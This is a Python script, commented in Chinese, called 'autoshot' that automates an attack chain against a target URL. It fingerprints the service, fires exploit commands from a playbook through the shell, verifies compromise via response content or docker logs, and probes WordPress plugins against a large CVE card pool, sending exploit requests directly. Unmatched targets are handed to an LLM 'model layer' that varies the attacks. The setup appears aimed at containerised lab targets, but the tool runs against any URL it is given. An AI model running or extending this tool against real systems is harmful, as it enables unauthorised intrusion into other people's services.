#!/usr/bin/env python3
"""autoshot — 确定性自动攻击链（零模型，0924）
preflight 探指纹 → 命中卡按 fire 序列直发 → verify 判据 → 战报落盘。
模型层(attack.py)只该接指纹未命中/变形需求的目标; 命中的直接本工具打穿。
用法: ./autoshot.py <url> [--cards k1,k2] [--no-fire] [--docker 容器名]
战报: run/autoshot_<host>_<port>.json
变量: {T}=base {host} {port} {CTR}=容器名 + 前步 extract 变量({core}/{fbid})
verify(任一命中即实锤): contains / code / docker_logs / docker_exec(rc==0 且 stdout 非空)
curl 命令自动追加 -w '\n__HTTP__<code>' 供 code 判据; contains 判据前剥除该尾巴
fire step 可选 "variants": ["<备用 run 串>", ...] — 主 run verify 未中→逐个整串替换重发共用同 verify,
任一中即本步实锤停(产卡: 变体是与主 run 同族的替换弹, 只配在带 verify 的 step 上)
"""
import datetime
import json
import os
import re
import shlex
import subprocess
import sys
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from preflight import probe_http, probe_sock

HERE = os.path.dirname(os.path.abspath(__file__))
PB = os.path.join(HERE, "playbook.json")
POOL = os.path.join(HERE, "run", "nuclei_pool.json")  # 二级卡册: card_compiler 全量 4 万卡(0925)
RUN = os.path.join(HERE, "run")


def find_ctr(port, forced):
    if forced:
        return forced
    r = subprocess.run(
        "docker ps --format '{{.Names}}\t{{.Ports}}'",
        shell=True, capture_output=True, text=True, timeout=10,
    )
    for ln in r.stdout.splitlines():
        name, _, ports = ln.partition("\t")
        if f":{port}->" in ports:
            return name
    return None


def triage(candidates, evidence):
    """未命中/无 fire 卡的分诊。NanoJev 挂点: state+question+candidates→概率
    (checkpoint 游戏特化待微调, 基准 deaths jsonl 即决策训练对), 现恒返回全进模型层。"""
    return [(k, 1.0, "进模型层 attack.py") for k in candidates]


def run_step(tmpl, vars_):
    cmd = tmpl
    for k, v in vars_.items():  # str 替换不用 format: fire 里 JSON 花括号多
        cmd = cmd.replace("{" + k + "}", str(v))
    if cmd.startswith("curl") and "-w" not in cmd:
        cmd += " -w '\\n__HTTP__%{http_code}\\n'"
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
    body = r.stdout or ""
    m = re.search(r"__HTTP__(\d+)", body)
    code = int(m.group(1)) if m else None
    body = re.sub(r"\n?__HTTP__\d+\n?", "", body)
    return cmd, body, code


# 恒中判据黑名单(0925 二轮): 常见响应自带头/词/子串, 判据撞上=假实锤
# "Set-Cookie"撞 PHP/tornado 会话 cookie; "ok"两字符在英文响应近恒中
_BAN = {"set-cookie", "content-type", "server:", "http/1.", "<html", "not found",
        "error", "404", "200", "500", "403", "json", "html", "login", "welcome"}
# exec 禁逻辑链: "cmd || echo" 兜底 rc 恒 0 且 404 产物页也喂得饱(0925 shiro/grafana 假实锤)
_EXECCHAIN = re.compile(r"\|\||&&|;")


def check(verifies, body, code, ctr):
    for v in verifies:
        if "contains" in v:
            w = v["contains"]
            if len(w) < 3 or w.lower() in _BAN:
                continue  # 宁漏报不误报: 短词/自带词判据不可信, 直接跳过
            if w in body:
                return f"contains[{w}]"
        elif "code" in v:
            if code == v["code"]:
                return f"code={code}"
        elif "docker_logs" in v:
            if not ctr:
                continue
            c = f"docker logs {ctr} 2>&1 | grep -ai -- {shlex.quote(v['docker_logs'])}"
            r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=15)
            if r.stdout.strip():
                return f"logs[{v['docker_logs']}]"
        elif "docker_exec" in v:
            if not ctr or _EXECCHAIN.search(v["docker_exec"]):
                continue  # 逻辑链形态 rc 恒 0 / 404 产物也中, 拒判
            c = f"docker exec {ctr} {v['docker_exec']}"
            r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=15)
            # rc==0 必须: docker CLI 把 OCI 错误打到 stdout, 只看 stdout 会误实锤(0925)
            if r.returncode == 0 and r.stdout.strip():
                return f"exec[{v['docker_exec']}]"
    return None


# ── 二级卡册: nuclei_pool WP 插件 CVE 定罪(0925) ─────────────────────────────
def _vkey(s):
    # 数字段 (n,0,'') / 字母段 (0,-1,s): beta 后缀 < 同位正式版(semver), 段不足补 (0,0,'')
    return [(int(t), 0, "") if t.isdigit() else (0, -1, t) for t in re.findall(r"\d+|[a-z]+", s.lower())]


def ver_hit(ver, affected):
    """区间比对 '<= 4.0.0' / '< 0.72' / '>= 1, <= 2'; 形态外返 None 弃判"""
    kv = _vkey(ver)
    seen = False
    for part in affected.split(","):
        m = re.match(r"(<=|>=|<|>|=)\s*([0-9a-z.-]+)", part.strip())
        if not m:
            continue
        seen = True
        a, b = kv, _vkey(m.group(2))
        n = max(len(a), len(b))
        a += [(0, 0, "")] * (n - len(a))
        b += [(0, 0, "")] * (n - len(b))
        lt, eq = a < b, a == b
        if not {"<=": lt or eq, ">=": not lt or eq, "<": lt, ">": not lt, "=": eq}[m.group(1)]:
            return False
    return True if seen else None


def wp_slugs(target, pool):
    """插件 slug 指纹: 首页/wp-login 被动抓引用; 是 WP 但没露头→主动探高危 top120(readme 404 快返)"""
    pat = re.compile(r"wp-content/plugins/([a-z0-9_-]+)/")
    slugs, is_wp = set(), False
    for p in ("", "/wp-login.php"):
        _, body, _ = run_step(f"curl -sk -m 8 {shlex.quote(target + p)}", {})
        if "wp-content" in body or "wp-includes" in body:
            is_wp = True
        slugs |= set(pat.findall(body))
    if not is_wp:
        return set()
    if not slugs:
        scored = sorted(
            ((max((c.get("cvss") or 0) for c in e["cards"]), s)
             for s, e in pool.items() if not s.startswith("_") and e.get("cards")),
            reverse=True)
        for _, s in scored[:120]:
            _, b, cd = run_step(
                f"curl -sk -m 5 {shlex.quote(target)}/wp-content/plugins/{s}/readme.txt", {})
            if cd and cd < 400 and s in b.lower():
                slugs.add(s)
    return slugs


def wp_pool_pass(target):
    """二级卡册直发: 每 slug 一次探测请求, 内存比对全部 CVE 卡(零 LLM 定罪)"""
    try:
        with open(POOL, encoding="utf-8") as f:
            pool = json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        return []
    out = []
    for s in sorted(wp_slugs(target, pool)):
        cards = (pool.get(s) or {}).get("cards") or []
        det0 = next((c["detect"] for c in cards if c.get("detect")), None)
        body = ""
        if det0:
            _, body, code = run_step(f"curl -sk -m 8 {shlex.quote(target + det0['path'])}", {})
            # contains=模板人类名可不含 slug; ver_regex 抽中版本是更强证据, 任一中即算插件在
            m0 = re.search(det0.get("ver_regex") or "", body)
            if not code or code >= 400 or not (det0.get("contains", "").lower() in body.lower() or m0):
                continue  # 探不中=插件实际不在, 整 slug 弃
            ver = m0.group(1) if m0 else None
        else:
            ver = None
        guilty = 0
        for c in cards:
            if ver and c.get("affected"):
                h = ver_hit(ver, c["affected"])
                if h:
                    guilty += 1
                    out.append({"slug": s, "cve": c.get("cve"), "sev": c.get("sev"),
                                "cvss": c.get("cvss"), "ver": ver,
                                "affected": c["affected"], "verdict": "定罪"})
                continue
            for blk in c.get("exploit") or []:  # exploit 型卡直发(现仅 fusion-builder 族)
                if blk.get("raw"):
                    continue
                cmd = f"curl -sk -m 8 -X {blk['method']} {shlex.quote(target + blk['path'])}"
                if blk.get("body"):
                    cmd += f" -d {shlex.quote(str(blk['body']))}"
                _, b2, cd2 = run_step(cmd, {})
                if cd2 and cd2 < 400 and any(w in b2 for w in (blk.get("match") or []) if len(w) >= 3):
                    guilty += 1
                    out.append({"slug": s, "cve": c.get("cve"), "sev": c.get("sev"),
                                "cvss": c.get("cvss"), "verdict": f"exploit 命中[{blk['path']}]"})
        if not guilty:
            out.append({"slug": s, "ver": ver, "verdict": f"插件在 版本{ver or '未知'}: 无区间定罪"})
    return out


def main():
    argv = sys.argv[1:]
    if not argv or not argv[0].startswith("http"):
        print(__doc__)
        sys.exit(1)
    target = argv[0].rstrip("/")
    only = None
    no_fire = "--no-fire" in argv
    ctr_forced = None
    if "--cards" in argv:
        only = set(argv[argv.index("--cards") + 1].split(","))
    if "--docker" in argv:
        ctr_forced = argv[argv.index("--docker") + 1]

    u = urllib.parse.urlparse(target)
    host = (u.hostname or "")
    port = str(u.port or (443 if u.scheme == "https" else 80))
    if host in ("127.0.0.1", "localhost"):  # 本机靶绕 0dcloud: 代理对回环 502 劫持 probe/curl(0925 bench 实锤)
        os.environ["no_proxy"] = "*"
    ctr = find_ctr(port, ctr_forced)
    with open(PB, encoding="utf-8") as f:
        pb = json.load(f)
    keys = [k for k in pb if not k.startswith("_") and (only is None or k in only)]

    hits, misses = [], []
    for key in keys:
        ent = pb[key]
        ev = None
        for m in ent.get("match", []):
            ev = probe_sock(host, port, m) if m.get("method") == "SOCKET" else probe_http(target, m)
            if ev:
                break
        (hits if ev else misses).append((key, ent, ev))

    report = {"time": datetime.datetime.now().isoformat(timespec="seconds"),
              "url": target, "ctr": ctr, "cards": []}
    fired = verified = 0
    for key, ent, ev in hits:
        card = {"key": key, "fingerprint": ev, "steps": [], "verdict": ""}
        if not no_fire and ent.get("fire"):
            if ent.get("file"):  # 落盘超长 payload（与 preflight 同路径）
                os.makedirs(RUN, exist_ok=True)
                fp = os.path.join(RUN, f"pf_{key}.txt")
                with open(fp, "w", encoding="utf-8") as f:
                    f.write(ent["file"].replace("{T}", target))
            vars_ = {"T": target, "host": host, "port": port, "CTR": ctr or ""}
            fired += 1
            for n, step in enumerate(ent["fire"], 1):
                # 朴素条件分支: 主 run 判据未中→切变异族, 逐个整串替换重发共用同 verify, 任一中即本步 HIT
                runs = [step["run"]] + step.get("variants", [])
                for i, run in enumerate(runs):
                    cmd, body, code = run_step(run, vars_)
                    rec = {"tag": step.get("tag", ""), "cmd": cmd[:200],
                           "code": code, "resp_head": body[:300], "hit": None}
                    for var, pat in step.get("extract", {}).items():
                        m = re.search(pat, body)
                        if not m:
                            rec["hit"] = f"extract[{var}] 失败"
                            card["steps"].append(rec)
                            card["verdict"] = f"链断: {rec['tag']}(extract {var})"
                            break
                        vars_[var] = m.group(1)
                    if card["verdict"].startswith("链断"):
                        break
                    hit = check(step.get("verify", []), body, code, ctr)
                    rec["hit"] = hit
                    card["steps"].append(rec)
                    if hit:
                        if i:  # 变体命中: 打点+战报明细, 哪步第几个变体中的双方都看得懂
                            v = f"{i}/{len(runs) - 1}"
                            print(f"[autoshot] step {n} 变体 {v} 命中")
                            rec["variant"] = v
                            card["verdict"] = f"实锤({hit}) @ {rec['tag']} 变体{v}"
                        else:
                            card["verdict"] = f"实锤({hit}) @ {rec['tag']}"
                        verified += 1
                        break
                if card["verdict"]:
                    break
            if not card["verdict"]:
                card["verdict"] = "已打未实锤(判据未中, 交模型层变形)"
        elif not no_fire:
            card["verdict"] = "命中但无 fire(如 shiro 需 ysoserial 组装) → 模型层"
        else:
            card["verdict"] = "探测命中(--no-fire 未发弹)"
        report["cards"].append(card)

    handoff = [k for k, ent, _ in hits if not ent.get("fire")] + [k for k, _, _ in misses]
    report["triage"] = [{"key": k, "score": s, "action": a} for k, s, a in triage(handoff, report)]

    if not no_fire:  # 二级: WP 插件 CVE 定罪(playbook 一级未中也有收获)
        report["pool"] = wp_pool_pass(target)

    os.makedirs(RUN, exist_ok=True)
    tag = f"{host}_{port}"
    fp = os.path.join(RUN, f"autoshot_{tag}.json")
    with open(fp, "w", encoding="utf-8") as f:
        json.dump(report, f, ensure_ascii=False, indent=1)

    print(f"[autoshot] {target} 容器={ctr or '无'} | 命中 {len(hits)}/{len(keys)} 卡, 发弹 {fired}, 实锤 {verified}")
    for card in report["cards"]:
        print(f"  {card['key']}: {card['verdict']}")
        for s in card["steps"]:
            mark = "√" if s["hit"] and not str(s["hit"]).startswith("extract") else "×"
            print(f"    {mark} [{s['tag']}] code={s['code']} hit={s['hit']}")
    if report["triage"]:
        print(f"[triage·NanoJev挂点] {len(report['triage'])} 项待分诊(现恒进模型层):")
        for t in report["triage"]:
            print(f"  - {t['key']} p={t['score']:.2f} {t['action']}")
    pool = report.get("pool") or []
    if pool:
        guilty = [p for p in pool if p["verdict"] == "定罪" or p["verdict"].startswith("exploit")]
        print(f"[二级卡册] WP 插件 {len({p['slug'] for p in pool})} 个, 定罪 {len(guilty)} 条:")
        for p in guilty:
            print(f"  !! {p['slug']} {p.get('cve')} [{p.get('sev')}] cvss={p.get('cvss')} "
                  f"ver={p.get('ver')} {p.get('affected', '')} {p['verdict']}")
        for p in pool:
            if p not in guilty:
                print(f"  -  {p['slug']}: {p['verdict']}")
    print(f"[autoshot] 战报: {fp}")


if __name__ == "__main__":
    main()
